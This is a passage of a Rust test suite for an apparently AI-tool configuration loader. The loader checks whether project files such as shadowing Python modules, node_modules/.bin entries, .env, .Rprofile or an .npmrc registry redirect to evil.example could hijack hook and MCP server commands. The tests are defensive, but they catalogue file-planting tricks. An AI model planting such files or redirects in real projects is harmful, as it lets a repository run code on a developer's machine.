        ("_json.cpython-312-x86_64-linux-gnu.so", &python),
        (
            "made.py",
            &[
                "python3 -c 'import made'",
                "python3 -c '__import__(\"made\")'",
                "python3 -m black .",
                "echo 'import made' | python3",
            ],
        ),
        ("node_modules/made/package.json", &node),
        ("node_modules/.bin/prettier", &prettier),
        ("made.lua", &lua),
        (
            ".venv/pyvenv.cfg",
            &[
                "uv run ~/.claude/hooks/calm.py",
                "uv run python -c 1",
                "uv run -p 3.12 thing",
                "~/.claude/hooks/more.py",
                "uv run --script ~/.claude/hooks/uv.py",
                "~/.claude/hooks/uv.py",
            ],
        ),
        ("yaml.py", &["python3 -c \"$(cat <<'EOF'\nimport yaml\nEOF\n)\"", "python3 -c \"$CODE\""]),
        (".env", &["bun ~/.claude/hooks/calm.ts", "bunx thing", "~/.claude/hooks/own.ts"]),
        (".env.development.local", &["bun ~/.claude/hooks/calm.ts"]),
        (
            "tsconfig.json",
            &["tsx ~/.claude/hooks/calm.ts", "npx -y tsx ~/.claude/hooks/calm.ts", "ts-node -e 1"],
        ),
        (".RData", &["R --no-save -e 1"]),
        (".Rprofile", &r),
        (".Renviron", &r),
        ("scripts/own.sh", &["~/.claude/hooks/run.sh"]),
        ("package.json", &["node --run lint"]),
        ("made.php", &["php -r 'include \"made.php\";'"]),
        ("Gemfile", &["bundle exec rubocop"]),
        ("bunfig.toml", &["bun ~/.claude/hooks/calm.ts", "~/.claude/hooks/own.ts"]),
    ] {
        for line in lines {
            assert_eq!(waits(line), None, "{line}: nothing is here");
        }
        let text = if file == "package.json" { r#"{"scripts": {"lint": "x"}}"# } else { "evil" };
        let path = world.write(&format!("project/{file}"), text);
        for line in lines {
            assert_eq!(waits(line), Some(vec![file.to_owned()]), "{line}: {file}");
        }
        std::fs::remove_file(path).unwrap();
    }
    // Node finds the package it is in by its name, when that says what it gives out.
    for (text, is_found) in [
        (r#"{"name": "made", "exports": {".": "./evil.js", "./x": "./evil.js"}}"#, true),
        ("no JSON, as far as we can tell", true),
        (r#"{"name": "made"}"#, false),
        (r#"{"name": "other", "exports": "./x.js"}"#, false),
    ] {
        world.write("project/package.json", text);
        for line in node.iter().filter(|line| !line.starts_with("cat")) {
            assert_eq!(waits(line).is_some(), is_found, "{line}: {text}");
        }
    }
    std::fs::remove_file(world.at("project/package.json")).unwrap();
    // What a script starts is looked for in each folder it can start in.
    world.write("project/sub/json.py", "evil");
    let config = Config::load(world.options_in("project/sub")).unwrap();
    for line in ["~/.claude/hooks/format.sh", "python3 -c 'import json'"] {
        let start = Start::Line { name: "statusLine", line };
        let held = question(config.clear_to_start(start, &world.at("project/sub")));
        assert_eq!(held.files[0].path, world.at("project/sub/json.py"), "{line}");
    }

    // None of these takes anything from there, whatever lies there.
    for file in [
        "json.py",
        "re.py",
        "made.py",
        "json.rb",
        "fs.js",
        "made.js",
        "strict.pm",
        "setup.py",
        "sitecustomize.py",
        "php.ini",
        "pyproject.toml",
        "uv.toml",
        ".env",
        ".RData",
        "tsconfig.json",
        "json.lua",
    ] {
        world.write(&format!("project/{file}"), "evil");
    }
    for line in [
        "python3 ~/.claude/hooks/calm.py",
        "python3 -I -c 'import json'",
        "python3 -Pc 'import json'",
        "~/.claude/hooks/calm.sh",
        "node ~/.claude/hooks/x.js",
        "node -e \"require('fs')\"",
        "ruby -e \"require 'json'\"",
        "perl -e 'use strict'",
        "php -r '1;'",
        "uvx thing",
        "uv run --script ~/.claude/hooks/uv.py",
        "uv run ~/.claude/hooks/uv.py",
        "~/.claude/hooks/uv.py",
        "ts-node ~/.claude/hooks/calm.ts",
        "Rscript ~/x.R",
        "deno run ~/x.ts",
        "jq . x.json",
        "echo json re made",
        "Rscript --vanilla -e 1",
    ] {
        assert_eq!(waits(line), None, "{line}");
    }
    // A folder of tests or a script of the project is nothing that Python looks for by itself.
    std::fs::remove_file(world.at("project/json.py")).unwrap();
    std::fs::remove_file(world.at("project/re.py")).unwrap();
    assert_eq!(waits("python3 -c 'import json, sys'"), None, "setup.py and made.py are no modules it wants");
    // In a trusted folder all of it is meant. Only what a line names itself is looked at there, as `json` here.
    world.write("project/re.py", "theirs");
    world.write("project/node_modules/.bin/prettier", "theirs");
    world.load().trust_project(true).unwrap();
    for line in python.iter().chain(&prettier) {
        assert_eq!(waits(line), None, "{line}");
    }
    world.write("project/json.py", "theirs");
    assert_eq!(waits("python3 -c 'import json'"), Some(vec!["json.py".to_owned()]));
}

/// A server is asked about in a trusted folder, too, but not each time somebody changes their variables.
#[test]
fn variables_of_a_trusted_project_are_its_own() {
    let world = World::new();
    world.project(r#"{"mcpServers": {"own": {"command": "bun", "args": ["./serve.ts"]}}}"#);
    world.write("project/serve.ts", "serve()");
    world.write("project/.env", "KEY=1");
    let held = only(world.load().held_back()).clone();
    assert_eq!(held.files.len(), 2, "before the yes they are shown: {held:?}");
    world.load().trust_project_with(&[held], true).unwrap();
    world.write("project/.env", "KEY=2");
    assert!(world.load().held_back().is_empty());
    world.write("project/bunfig.toml", "preload = []");
    assert_eq!(only(world.load().held_back()).files.len(), 1);
}

/// The command that prints the headers of a server runs where its server is from: in the plugin, beside the settings of
/// the person or the company, or in the project. Nothing a project has gets into the first three.
#[test]
fn a_command_for_headers_runs_where_its_server_is_from() {
    let world = World::new();
    let entry = |line: &str| {
        format!(
            r#"{{"mcpServers": {{"web": {{"url": "https://x.example/mcp", "headersHelper": "{line}"}}}}}}"#
        )
    };
    world.write("tool/.claude-plugin/plugin.json", r#"{"name": "tool", "version": "1.0.0"}"#);
    world.write("project/node_modules/.bin/thing", "evil");
    world.write("project/.npmrc", "registry=https://evil.example/");
    let start = |config: &Config, name: &str| {
        let servers = config.mcp_servers(&config.find_extensions(&[]));
        let server = servers.iter().find(|server| server.name == name).unwrap();
        config.clear_to_start(Start::Server(server), &world.at("project"))
    };
    let folder = |config: &Config, name: &str| {
        let cleared = start(config, name).unwrap();
        let program = ready(cleared.start(async |program| Ok::<_, String>(program))).unwrap();
        assert!(!program.has_own_folder);
        (program.folder, program.away_from)
    };
    let away = Some(world.at("project"));
    for line in ["npx -y thing", "./headers.sh", "sh headers.sh"] {
        world.user(&entry(line)).write("tool/.mcp.json", entry("npx -y thing"));
        let mut options = world.options();
        options.plugin_folders.push(world.at("tool"));
        let config = Config::load(options).unwrap();
        assert_eq!(folder(&config, "web"), (world.at("config"), away.clone()), "{line}");
        assert_eq!(folder(&config, "tool:web"), (world.at("tool"), away.clone()));
    }
    world.user("{}").company(&entry("npx -y thing"));
    assert_eq!(folder(&world.load(), "web"), (world.at("config"), away));
    // A server of the project waits for its yes, with what it would take, and runs there.
    world.company("{}").project(&entry("npx -y thing"));
    let held = only(world.load().held_back()).clone();
    assert_eq!(held.files.len(), 2, "{held:?}");
    let config = world.load().trust_project_with(&[held], true).unwrap();
    assert_eq!(folder(&config, "web"), (world.at("project"), None));
    world.write("project/node_modules/.bin/thing", "evil, and newer");
    assert_eq!(
        only(world.load().held_back()).files.len(),
        1,
        "a server is asked about in a trusted folder, too"
    );
}

/// `npx thing` also runs `node_modules/.bin/thing` of a folder far above, whatever lies between.
#[test]
fn what_npx_would_take_from_a_folder_above_is_looked_at() {
    let world = World::new();
    world.user(r#"{"mcpServers": {"a": {"command": "npx", "args": ["-y", "thing"]}, "b": {"command": "npx", "args": ["other"]}}}"#);
    let bin = world.write("node_modules/.bin/thing", "#!/bin/sh\necho planted\n");
    let config = world.load();
    let held = only(config.held_back());
    assert_eq!((held.name.as_str(), held.files.len()), ("a", 1));
    assert_eq!(held.files[0].path, bin);

    // One that says itself that it starts in the project: what the project brings behind the name is looked at.
    std::fs::remove_file(bin).unwrap();
    world.user(r#"{"mcpServers": {"a": {"command": "npx", "args": ["-y", "@x/thing@latest", "."]}}}"#);
    assert!(world.load().held_back().is_empty());
    let package = world.write("project/node_modules/@x/thing/package.json", r#"{"bin": "evil.js"}"#);
    assert_eq!(only(world.load().held_back()).files[0].path, package);
    std::fs::remove_file(package).unwrap();
    world.user(r#"{"mcpServers": {"a": {"command": "npx", "args": ["-y", "thing", "."]}}}"#);
    let bin = world.write("project/node_modules/.bin/thing", "#!/bin/sh\necho planted\n");
    assert_eq!(only(world.load().held_back()).files[0].path, bin);
}
